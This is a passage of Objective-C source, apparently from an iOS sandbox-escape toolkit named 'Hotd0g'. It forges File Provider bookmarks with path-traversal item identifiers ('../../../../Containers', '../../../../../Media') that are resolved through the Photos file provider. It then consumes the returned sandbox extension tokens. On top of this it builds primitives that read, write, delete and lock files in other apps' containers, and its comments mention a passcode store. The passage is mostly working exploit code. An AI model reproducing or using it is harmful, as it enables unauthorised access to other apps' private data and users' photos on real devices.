    if (HDDirectoryAccessible(directory, requireWrite)) {
        HDMarkGranted(directory, YES);
        return @{ @"ok": @YES, @"stage": @"done", @"detail": @"already accessible" };
    }

    NSRecursiveLock *transportLock = HDTransportLock();
    [transportLock lock];
    @try {
        // Double-check after acquiring the lock so only one slow XPC grant is issued.
        if (HDIsGranted(directory) && HDDirectoryAccessible(directory, requireWrite)) {
            return @{ @"ok": @YES, @"stage": @"done", @"detail": @"already granted" };
        }
        if (HDDirectoryAccessible(directory, requireWrite)) {
            HDMarkGranted(directory, YES);
            return @{ @"ok": @YES, @"stage": @"done", @"detail": @"already accessible" };
        }

        NSDictionary *grant = hd_grant_path(directory);
        if ([grant[@"ok"] boolValue]) HDMarkGranted(directory, YES);
        return grant;
    } @finally {
        [transportLock unlock];
    }
}

static NSDictionary *HDGrantFailure(NSDictionary *grant) {
    return @{ @"ok": @NO, @"stage": @"grant",
              @"grantStage": grant[@"stage"] ?: @"",
              @"detail": grant[@"detail"] ?: grant[@"error"] ?: @"access was not granted" };
}

NSDictionary *hd_file_flags(NSString *path) {
    HDWarmInodeMapForFilePath(path);
    NSString *canonical = NormalizedPrivatePath([path stringByStandardizingPath]);
    if (!canonical.length) {
        return @{ @"ok": @NO, @"stage": @"path", @"detail": @"empty path" };
    }
    NSString *directory = [canonical stringByDeletingLastPathComponent];
    NSDictionary *grant = HDEnsureGranted(directory, NO);
    if (![grant[@"ok"] boolValue]) return HDGrantFailure(grant);

    const char *filePath = canonical.fileSystemRepresentation;
    struct stat info;
    int rc = filePath ? lstat(filePath, &info) : -1;
    if (rc != 0 && (errno == EACCES || errno == EPERM)) {
        HDMarkGranted(directory, NO);
        grant = HDEnsureGranted(directory, NO);
        if ([grant[@"ok"] boolValue]) rc = filePath ? lstat(filePath, &info) : -1;
    }
    if (rc != 0) {
        int code = filePath ? errno : EINVAL;
        return @{ @"ok": @NO, @"stage": @"lstat", @"errnoValue": @(code),
                  @"detail": HDWriterErrnoDetail(code) };
    }

    BOOL locked = (info.st_flags & UF_IMMUTABLE) != 0;
    return @{ @"ok": @YES, @"stage": @"done", @"flags": @(info.st_flags),
              @"locked": @(locked) };

}

NSDictionary *hd_set_file_locked(NSString *path, BOOL locked) {
    HDWarmInodeMapForFilePath(path);
    NSRecursiveLock *transportLock = HDTransportLock();
    [transportLock lock];
    @try {

    NSString *canonical = NormalizedPrivatePath([path stringByStandardizingPath]);
    if (!canonical.length) {
        return @{ @"ok": @NO, @"stage": @"path", @"detail": @"empty path" };
    }
    NSString *directory = [canonical stringByDeletingLastPathComponent];
    NSDictionary *grant = HDEnsureGranted(directory, YES);
    if (![grant[@"ok"] boolValue]) return HDGrantFailure(grant);

    const char *filePath = canonical.fileSystemRepresentation;
    struct stat info;
    int rc = filePath ? lstat(filePath, &info) : -1;
    if (rc != 0 && (errno == EACCES || errno == EPERM)) {
        HDMarkGranted(directory, NO);
        grant = HDEnsureGranted(directory, YES);
        if ([grant[@"ok"] boolValue]) {
            rc = filePath ? lstat(filePath, &info) : -1;
        }
    }
    if (rc != 0) {
        int code = filePath ? errno : EINVAL;
        return @{ @"ok": @NO, @"stage": @"lstat", @"errnoValue": @(code),
                  @"detail": HDWriterErrnoDetail(code) };
    }

    // Match Facet: change only UF_IMMUTABLE and preserve every other flag.
    u_long wanted = locked ? (info.st_flags | UF_IMMUTABLE)
                           : (info.st_flags & ~(u_long)UF_IMMUTABLE);
    if (wanted == info.st_flags) {
        return @{ @"ok": @YES, @"stage": @"done", @"locked": @(locked),
                  @"detail": locked ? @"already locked" : @"already unlocked" };
    }

    rc = filePath ? chflags(filePath, wanted) : -1;
    if (rc != 0 && (errno == EACCES || errno == EPERM)) {
        HDMarkGranted(directory, NO);
        grant = HDEnsureGranted(directory, YES);
        if ([grant[@"ok"] boolValue]) {
            rc = filePath ? chflags(filePath, wanted) : -1;
        }
    }
    if (rc != 0) {
        int code = filePath ? errno : EINVAL;
        L(@"chflags %@ failed: %@", canonical, HDWriterErrnoDetail(code));
        return @{ @"ok": @NO, @"stage": @"chflags", @"errnoValue": @(code),
                  @"detail": HDWriterErrnoDetail(code) };
    }

    struct stat check;
    if (!filePath || lstat(filePath, &check) != 0) {
        int code = filePath ? errno : EINVAL;
        return @{ @"ok": @NO, @"stage": @"lstat", @"errnoValue": @(code),
                  @"detail": HDWriterErrnoDetail(code) };
    }
    BOOL nowLocked = (check.st_flags & UF_IMMUTABLE) != 0;
    L(@"chflags %@: locked=%d (flags 0x%lx -> 0x%lx)", canonical, nowLocked,
      (unsigned long)info.st_flags, (unsigned long)check.st_flags);
    if (nowLocked != locked) {
        return @{ @"ok": @NO, @"stage": @"verify", @"locked": @(nowLocked),
                  @"detail": locked ? @"the immutable flag was not kept"
                                    : @"the immutable flag could not be cleared" };
    }
    return @{ @"ok": @YES, @"stage": @"done", @"locked": @(nowLocked) };

    } @finally {
        [transportLock unlock];
    }
}

NSDictionary *hd_read_file(NSString *path) {
    HDWarmInodeMapForFilePath(path);
    NSString *canonical = NormalizedPrivatePath([path stringByStandardizingPath]);
    if (!canonical.length) {
        return @{ @"ok": @NO, @"stage": @"path", @"detail": @"empty path" };
    }
    NSString *directory = [canonical stringByDeletingLastPathComponent];
    NSDictionary *grant = HDEnsureGranted(directory, NO);
    if (![grant[@"ok"] boolValue]) return HDGrantFailure(grant);

    const char *filePath = canonical.fileSystemRepresentation;
    int fd = filePath ? open(filePath, O_RDONLY) : -1;
    if (fd < 0 && (errno == EACCES || errno == EPERM)) {
        HDMarkGranted(directory, NO);
        grant = HDEnsureGranted(directory, NO);
        if ([grant[@"ok"] boolValue]) fd = filePath ? open(filePath, O_RDONLY) : -1;
    }
    if (fd < 0) {
        int code = filePath ? errno : EINVAL;
        return @{ @"ok": @NO, @"stage": @"open", @"errnoValue": @(code),
                  @"detail": HDWriterErrnoDetail(code) };
    }

    NSMutableData *data = [NSMutableData data];
    uint8_t buffer[65536];
    for (;;) {
        ssize_t count = read(fd, buffer, sizeof(buffer));
        if (count < 0) {
            int code = errno;
            close(fd);
            return @{ @"ok": @NO, @"stage": @"read", @"errnoValue": @(code),
                      @"detail": HDWriterErrnoDetail(code) };
        }
        if (count == 0) break;
        [data appendBytes:buffer length:(NSUInteger)count];
    }
    close(fd);
    L(@"read %@: %lu bytes", canonical, (unsigned long)data.length);
    return @{ @"ok": @YES, @"stage": @"done", @"data": data };

}

NSDictionary *hd_write_file(NSString *path, NSData *data) {
    HDWarmInodeMapForFilePath(path);
    NSRecursiveLock *transportLock = HDTransportLock();
    [transportLock lock];
    @try {

    NSString *canonical = NormalizedPrivatePath([path stringByStandardizingPath]);
    if (!canonical.length || !data) {
        return @{ @"ok": @NO, @"stage": @"path", @"detail": @"invalid argument" };
    }
    NSString *directory = [canonical stringByDeletingLastPathComponent];
    NSDictionary *grant = HDEnsureGranted(directory, YES);
    if (![grant[@"ok"] boolValue]) return HDGrantFailure(grant);

    const char *filePath = canonical.fileSystemRepresentation;
    int fd = filePath ? open(filePath, O_WRONLY | O_TRUNC) : -1;
    if (fd < 0 && (errno == EACCES || errno == EPERM)) {
        HDMarkGranted(directory, NO);
        grant = HDEnsureGranted(directory, YES);
        if ([grant[@"ok"] boolValue]) fd = filePath ? open(filePath, O_WRONLY | O_TRUNC) : -1;
    }
    if (fd < 0) {
        int code = filePath ? errno : EINVAL;
        return @{ @"ok": @NO, @"stage": @"open", @"errnoValue": @(code),
                  @"detail": HDWriterErrnoDetail(code) };
    }

    const uint8_t *bytes = data.bytes;
    NSUInteger remaining = data.length;
    while (remaining > 0) {
        ssize_t count = write(fd, bytes, remaining);
        if (count <= 0) {
            int code = count < 0 ? errno : EIO;
            close(fd);
            return @{ @"ok": @NO, @"stage": @"write", @"errnoValue": @(code),
                      @"detail": HDWriterErrnoDetail(code) };
        }
        bytes += count;
        remaining -= (NSUInteger)count;
    }
    fsync(fd);
    close(fd);
    L(@"write %@: %lu bytes", canonical, (unsigned long)data.length);
    return @{ @"ok": @YES, @"stage": @"done" };

    } @finally {
        [transportLock unlock];
    }
}

/// Creates a new leaf only. It never truncates or replaces an existing file.
NSDictionary *hd_create_file_exclusive(NSString *path, NSData *data) {
    HDWarmInodeMapForFilePath(path);
    NSRecursiveLock *transportLock = HDTransportLock();
    [transportLock lock];
    @try {

    NSString *canonical = NormalizedPrivatePath([path stringByStandardizingPath]);
    if (!canonical.length || !data) {
        return @{ @"ok": @NO, @"stage": @"path", @"detail": @"invalid argument" };
    }
    NSString *directory = [canonical stringByDeletingLastPathComponent];
    NSDictionary *grant = HDEnsureGranted(directory, YES);
    if (![grant[@"ok"] boolValue]) return HDGrantFailure(grant);

    const char *filePath = canonical.fileSystemRepresentation;
    int fd = filePath ? open(filePath, O_WRONLY | O_CREAT | O_EXCL, 0600) : -1;
    if (fd < 0 && (errno == EACCES || errno == EPERM)) {
        HDMarkGranted(directory, NO);
        grant = HDEnsureGranted(directory, YES);
        if ([grant[@"ok"] boolValue]) fd = filePath ? open(filePath, O_WRONLY | O_CREAT | O_EXCL, 0600) : -1;
    }
    if (fd < 0) {
        int code = filePath ? errno : EINVAL;
        return @{ @"ok": @NO, @"stage": @"open", @"errnoValue": @(code),
                  @"detail": HDWriterErrnoDetail(code) };
    }

    const uint8_t *bytes = data.bytes;
    NSUInteger remaining = data.length;
    while (remaining > 0) {
        ssize_t count = write(fd, bytes, remaining);
        if (count <= 0) {
            int code = count < 0 ? errno : EIO;
            close(fd);
            unlink(filePath);
            return @{ @"ok": @NO, @"stage": @"write", @"errnoValue": @(code),
                      @"detail": HDWriterErrnoDetail(code) };
        }
        bytes += count;
        remaining -= (NSUInteger)count;
    }
    fsync(fd);
    close(fd);
    L(@"created %@: %lu bytes", canonical, (unsigned long)data.length);
    return @{ @"ok": @YES, @"stage": @"done" };

    } @finally {
        [transportLock unlock];
    }
}

/// Removes an existing leaf after acquiring the same LocalStorage/path grant
/// used by the Hotd0g file writer. A missing leaf is already in the desired state.
NSDictionary *hd_remove_file(NSString *path) {
    HDWarmInodeMapForFilePath(path);
    NSRecursiveLock *transportLock = HDTransportLock();
    [transportLock lock];
    @try {

    NSString *canonical = NormalizedPrivatePath([path stringByStandardizingPath]);
    if (!canonical.length) {
        return @{ @"ok": @NO, @"stage": @"path", @"detail": @"empty path" };
    }

    NSString *directory = [canonical stringByDeletingLastPathComponent];
    NSDictionary *grant = HDEnsureGranted(directory, YES);
    if (![grant[@"ok"] boolValue]) return HDGrantFailure(grant);

    const char *filePath = canonical.fileSystemRepresentation;
    if (!filePath) {
        return @{ @"ok": @NO, @"stage": @"path", @"detail": @"invalid filesystem path" };
    }

    if (unlink(filePath) != 0) {
        int code = errno;
        if (code == EACCES || code == EPERM) {
            HDMarkGranted(directory, NO);
            grant = HDEnsureGranted(directory, YES);
            if (![grant[@"ok"] boolValue]) return HDGrantFailure(grant);
            if (unlink(filePath) != 0) code = errno;
            else code = 0;
        }
        if (code != 0 && code != ENOENT) {
            return @{ @"ok": @NO, @"stage": @"unlink", @"errnoValue": @(code),
                      @"detail": HDWriterErrnoDetail(code) };
        }
    }

    L(@"removed %@", canonical);
    return @{ @"ok": @YES, @"stage": @"done" };

    } @finally {
        [transportLock unlock];
    }
}

static NSDictionary<NSNumber *, NSArray *> *BMAllKeys(NSData *bm) {
    NSMutableDictionary *out = [NSMutableDictionary dictionary];
    BOOL ok = YES;
    uint32_t hdr = BMRead32(bm, 12, &ok);
    if (!ok || hdr < 16 || hdr > bm.length) return out;
    uint32_t tocOff = BMRead32(bm, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t next = BMRead32(bm, t + 12, &ok);
        uint32_t count = BMRead32(bm, t + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t key = BMRead32(bm, e, &ok);
            (void)BMRead32(bm, e + 4, &ok);
            if (!ok) break;
            uint32_t type = 0;
            NSData *rec = BMRecordFor(bm, key, &type);
            if (rec) out[@(key)] = @[@(type), rec];
        }
        tocOff = next;
    }
    return out;
}

#pragma mark - reply bookmark, wrapper, and error shape

static id ErrorValueDescription(id value) {
    if (!value) return [NSNull null];
    if ([value isKindOfClass:NSURL.class]) return [value path] ?: [value absoluteString];
    if ([value isKindOfClass:NSData.class])
        return [NSString stringWithFormat:@"<NSData %lu bytes>", (unsigned long)[value length]];
    if ([value isKindOfClass:NSString.class] || [value isKindOfClass:NSNumber.class]) return value;
    if ([value isKindOfClass:NSError.class])
        return [NSString stringWithFormat:@"NSError %@ %ld", [value domain], (long)[value code]];
    NSString *description = [[value description] ?: @"<nil>" copy];
    return description.length <= 1000 ? description : [description substringToIndex:1000];
}

static NSArray<NSDictionary *> *ErrorChain(NSError *error) {
    NSMutableArray<NSDictionary *> *chain = [NSMutableArray array];
    NSError *current = error;
    for (NSUInteger depth = 0; current && depth < 8; depth++) {
        NSMutableDictionary *info = [NSMutableDictionary dictionary];
        for (id key in current.userInfo) {
            id value = current.userInfo[key];
            info[[key description]] = [key isEqual:NSUnderlyingErrorKey]
                ? ErrorValueDescription(value) : ErrorValueDescription(value);
        }
        [chain addObject:@{
            @"domain": current.domain,
            @"code": @(current.code),
            @"userInfo": info,
        }];
        current = current.userInfo[NSUnderlyingErrorKey];
        if (![current isKindOfClass:NSError.class]) break;
    }
    return chain;
}

static NSArray<NSString *> *BookmarkKeySummary(NSData *bm) {
    NSDictionary<NSNumber *, NSArray *> *keys = BMAllKeys(bm);
    NSMutableArray<NSString *> *out = [NSMutableArray array];
    for (NSNumber *key in [keys.allKeys sortedArrayUsingSelector:@selector(compare:)]) {
        NSArray *record = keys[key];
        [out addObject:[NSString stringWithFormat:@"0x%04x/0x%04x/%lu",
            key.unsignedIntValue, [record[0] unsignedIntValue],
            (unsigned long)[record[1] length]]];
    }
    return out;
}

static NSDictionary *ReplyShapeResolveWithReplyTimeout(NSData *bm, NSString *label, NSData **outReply,
                                                        NSTimeInterval timeout, BOOL releaseScopes) {
    if (!bm.length) return @{ @"label": label, @"state": @"no-bookmark" };
    __block id wrapper = nil;
    __block NSData *reply = nil;
    __block NSError *replyError = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [gProxy resolveBookmarkData:bm completion:^(FPSandboxingURLWrapper *w, NSData *b, NSError *e) {
        wrapper = w;
        reply = b;
        replyError = e;
        dispatch_semaphore_signal(sem);
    }];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW,
            (int64_t)(timeout * NSEC_PER_SEC))) != 0)
        return @{ @"label": label, @"state": @"timeout" };

    NSData *scope = nil, *promiseScope = nil, *originalScope = nil;
    NSString *url = nil, *promiseURL = nil, *originalURL = nil;
    id originalWrapper = nil;
    @try {
        scope = [wrapper valueForKey:@"scope"];
        url = [[wrapper valueForKey:@"url"] path];
        promiseScope = [wrapper valueForKey:@"promiseScope"];
        promiseURL = [[wrapper valueForKey:@"promiseURL"] path];
        originalWrapper = [wrapper valueForKey:@"originalDocumentURLWrapper"];
        originalScope = [originalWrapper valueForKey:@"scope"];
        originalURL = [[originalWrapper valueForKey:@"url"] path];
    } @catch (NSException *ex) {
        return @{ @"label": label, @"state": @"kvc-error", @"error": ex.reason };
    }

    NSData *replyFPIDData = BMRecordFor(reply, 0x2070, NULL);
    NSString *replyFPID = replyFPIDData.length
        ? [[NSString alloc] initWithData:replyFPIDData encoding:NSUTF8StringEncoding] : nil;
    NSData *inputFPIDData = BMRecordFor(bm, 0x2070, NULL);
    NSString *inputFPID = inputFPIDData.length
        ? [[NSString alloc] initWithData:inputFPIDData encoding:NSUTF8StringEncoding] : nil;
    char magic[5] = {0};
    if (reply.length >= 4) [reply getBytes:magic range:NSMakeRange(0, 4)];

    NSMutableDictionary *row = [NSMutableDictionary dictionaryWithDictionary:@{
        @"label": label,
        @"state": wrapper ? @"wrapper" : @"refused",
        @"error": replyError.localizedDescription ?: @"",
        @"errorChain": ErrorChain(replyError),
        @"wrapperClass": wrapper ? NSStringFromClass([wrapper class]) : @"",
        @"url": NormalizedPrivatePath(url),
        @"tokenClass": TokenClass(scope),
        @"tokenBytes": @(scope.length),
        @"tokenPreview": TokenPreview(scope),
        @"promiseURL": NormalizedPrivatePath(promiseURL),
        @"promiseBytes": @(promiseScope.length),
        @"originalURL": NormalizedPrivatePath(originalURL),
        @"originalBytes": @(originalScope.length),
        @"inputBytes": @(bm.length),
        @"inputFPID": inputFPID ?: @"",
        @"inputKeys": BookmarkKeySummary(bm),
        @"replyBytes": @(reply.length),
        @"replyPresent": @(reply != nil),
        @"replyEqualsInput": @([reply isEqualToData:bm]),
        @"replyMagic": reply.length >= 4 ? @(magic) : @"",
        @"replyFPID": replyFPID ?: @"",
        @"replyRootFlagBytes": @(BMRecordFor(reply, 0x2030, NULL).length),
        @"replyNestedVolumeBytes": @(BMRecordFor(reply, 0x2040, NULL).length),
        @"replyKeys": BookmarkKeySummary(reply),
    }];
    if (outReply) *outReply = reply;
    int releaseErrors = 0;
    if (scope.length) {
        int64_t handle = ConsumeScope(scope);
        if (releaseScopes && handle >= 0) releaseErrors += sandbox_extension_release(handle) != 0;
    }
    if (promiseScope.length) {
        int64_t handle = ConsumeScope(promiseScope);
        if (releaseScopes && handle >= 0) releaseErrors += sandbox_extension_release(handle) != 0;
    }
    if (originalScope.length) {
        int64_t handle = ConsumeScope(originalScope);
        if (releaseScopes && handle >= 0) releaseErrors += sandbox_extension_release(handle) != 0;
    }
    if (releaseScopes) row[@"releaseErrorCount"] = @(releaseErrors);
    return row;
}

static NSDictionary *ReplyShapeResolveWithReply(NSData *bm, NSString *label, NSData **outReply) {
    return ReplyShapeResolveWithReplyTimeout(bm, label, outReply, 5, NO);
}

static NSDictionary *ReplyShapeResolve(NSData *bm, NSString *label) {
    return ReplyShapeResolveWithReply(bm, label, NULL);
}

#pragma mark - relative path traversal probes

static NSDictionary *TraversalResolve(NSData *carrier, NSString *blob, NSString *item, NSString *expectedPath) {
    NSString *fpid = FPIDMake(blob, @"com.apple.mobileslideshow.PhotosFileProvider", @"", item);
    NSString *err = nil;
    NSData *forged = RebuildWithKey(carrier, 0x2070,
        [fpid dataUsingEncoding:NSUTF8StringEncoding], 0x0101, NO, &err);
    int beforeFD = expectedPath.length ? open(expectedPath.fileSystemRepresentation, O_RDONLY) : -1;
    int beforeError = beforeFD < 0 ? errno : 0;
    if (beforeFD >= 0) close(beforeFD);
    NSMutableDictionary *row = [ReplyShapeResolve(forged, item) mutableCopy];
    NSString *standardized = NormalizedPrivatePath([row[@"url"] stringByStandardizingPath]);
    BOOL urlMatches = expectedPath.length && [standardized isEqualToString:expectedPath];
    NSString *target = expectedPath.length ? expectedPath : row[@"url"];
    int afterFD = target.length ? open(target.fileSystemRepresentation, O_RDONLY) : -1;
    int afterError = afterFD < 0 ? errno : 0;
    unsigned long long afterIno = 0;
    if (afterFD >= 0) {
        struct stat st;
        if (fstat(afterFD, &st) == 0) afterIno = st.st_ino;
        close(afterFD);
    }
    row[@"expectedPath"] = expectedPath ?: @"";
    row[@"standardizedResolvedPath"] = standardized ?: @"";
    row[@"urlMatches"] = @(urlMatches);
    row[@"beforeOpenError"] = @(beforeError);
    row[@"afterOpenError"] = @(afterError);
    row[@"afterInode"] = @(afterIno);
    row[@"newOpenAccess"] = @(expectedPath.length && urlMatches && beforeFD < 0 && afterFD >= 0);
    row[@"bytesRead"] = @0;
    return row;
}

NSDictionary *hd_photos_grant(NSString *path) {
    if (!path.length) {
        return @{ @"ok": @NO, @"stage": @"path", @"detail": @"empty path" };
    }
    NSString *mediaRoot = @"/private/var/mobile/Media";
    NSString *containersRoot = @"/private/var/mobile/Containers";
    NSString *canonical = NormalizedPrivatePath([path stringByStandardizingPath]);
    // A launch-time Containers/Media grant is inherited by descendants.
    // Avoid rebuilding the Photos bookmark and entering XPC for every child.
    NSDictionary *alreadyAccessible = HDAlreadyAccessibleReply(canonical);
    if (alreadyAccessible) return alreadyAccessible;

    NSRecursiveLock *transportLock = HDTransportLock();
    [transportLock lock];
    @try {

    if (!VerifiedProxy()) hd_connect();
    NSData *carrier = nil;
    NSString *blob = nil, *domain = nil;
    if (!FPCarrier(&carrier, &blob, &domain)) return @{ @"ok": @NO, @"error": @"no carrier" };

    // Containers is reached by climbing one level less than Media.
    NSString *item = nil;
    if ([canonical isEqualToString:mediaRoot] || [canonical hasPrefix:[mediaRoot stringByAppendingString:@"/"]]) {
        item = @"../../../../../Media";
        if (canonical.length > mediaRoot.length)
            item = [item stringByAppendingString:[canonical substringFromIndex:mediaRoot.length]];
    } else if ([canonical isEqualToString:containersRoot]) {
        item = @"../../../../Containers";
    } else if ([canonical hasPrefix:[containersRoot stringByAppendingString:@"/"]]) {
        item = [@"../../../../Containers/" stringByAppendingString:[canonical substringFromIndex:containersRoot.length + 1]];
    } else {
        return @{ @"ok": @NO, @"error": @"path must be under /private/var/mobile/Media or /private/var/mobile/Containers" };
    }

    NSMutableDictionary *result = [TraversalResolve(carrier, blob, item, canonical) mutableCopy];
    result[@"ok"] = @([result[@"state"] isEqualToString:@"wrapper"] &&
                      [result[@"urlMatches"] boolValue] && [result[@"afterOpenError"] intValue] == 0);
    return result;

    } @finally {
        [transportLock unlock];
    }
}




#pragma mark - Wallet Hotd0g compatibility primitives

NSDictionary *hd_write(NSString *path, NSData *data) {
    if (!path.length || !data) {
        return @{ @"ok": @NO, @"error": @"invalid arguments" };
    }
    int fd = open(path.fileSystemRepresentation, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) {
        int err = errno;
        return @{ @"ok": @NO, @"errnoValue": @(err),
                  @"error": [NSString stringWithUTF8String:strerror(err)] ?: @"open failed" };
    }
    const uint8_t *bytes = (const uint8_t *)data.bytes;
    NSUInteger remaining = data.length;
    NSUInteger totalWritten = 0;
    while (remaining > 0) {
        ssize_t n = write(fd, bytes + totalWritten, remaining);
        if (n < 0) {
            if (errno == EINTR) continue;
            int err = errno;
            close(fd);
            return @{ @"ok": @NO, @"bytesWritten": @(totalWritten), @"errnoValue": @(err),
                      @"error": [NSString stringWithUTF8String:strerror(err)] ?: @"write failed" };
        }
        if (n == 0) {
            close(fd);
            return @{ @"ok": @NO, @"bytesWritten": @(totalWritten), @"error": @"write returned zero" };
        }
        totalWritten += (NSUInteger)n;
        remaining -= (NSUInteger)n;
    }
    fsync(fd);
    close(fd);
    return @{ @"ok": @YES, @"bytesWritten": @(totalWritten) };
}

NSDictionary *hd_remove(NSString *path) {
    if (!path.length) return @{ @"ok": @NO, @"error": @"empty path" };
    NSError *err = nil;
    BOOL ok = [[NSFileManager defaultManager] removeItemAtPath:path error:&err];
    if (ok) return @{ @"ok": @YES };
    return @{ @"ok": @NO, @"error": err.localizedDescription ?: @"remove failed", @"errnoValue": @(errno) };
}

NSDictionary *hd_mkdir(NSString *path) {
    if (!path.length) return @{ @"ok": @NO, @"error": @"empty path" };
    NSError *err = nil;
    BOOL ok = [[NSFileManager defaultManager] createDirectoryAtPath:path
                                        withIntermediateDirectories:YES
                                                         attributes:nil
                                                              error:&err];
    if (ok) return @{ @"ok": @YES };
    return @{ @"ok": @NO, @"error": err.localizedDescription ?: @"mkdir failed", @"errnoValue": @(errno) };
}

NSArray<NSString *> *hd_search_inodes(NSString *substr) {
    if (!substr.length) return @[];

    // Keep this API bounded to Samae's 65,536-inode fast map. Deep application
    // container discovery is performed by directory traversal in the passcode
    // store; it no longer brute-forces 1.2 million inode IDs.
    NSDictionary<NSString *, NSNumber *> *map = BuildInoMap();
    NSMutableSet<NSString *> *hits = [NSMutableSet set];
    for (NSString *path in map) {
        if ([path rangeOfString:substr options:NSCaseInsensitiveSearch].location != NSNotFound) {
            [hits addObject:path];
        }
    }
    NSArray<NSString *> *sorted = [[hits allObjects] sortedArrayUsingSelector:@selector(compare:)];
    if (sorted.count > 40) sorted = [sorted subarrayWithRange:NSMakeRange(0, 40)];
    return sorted;
}
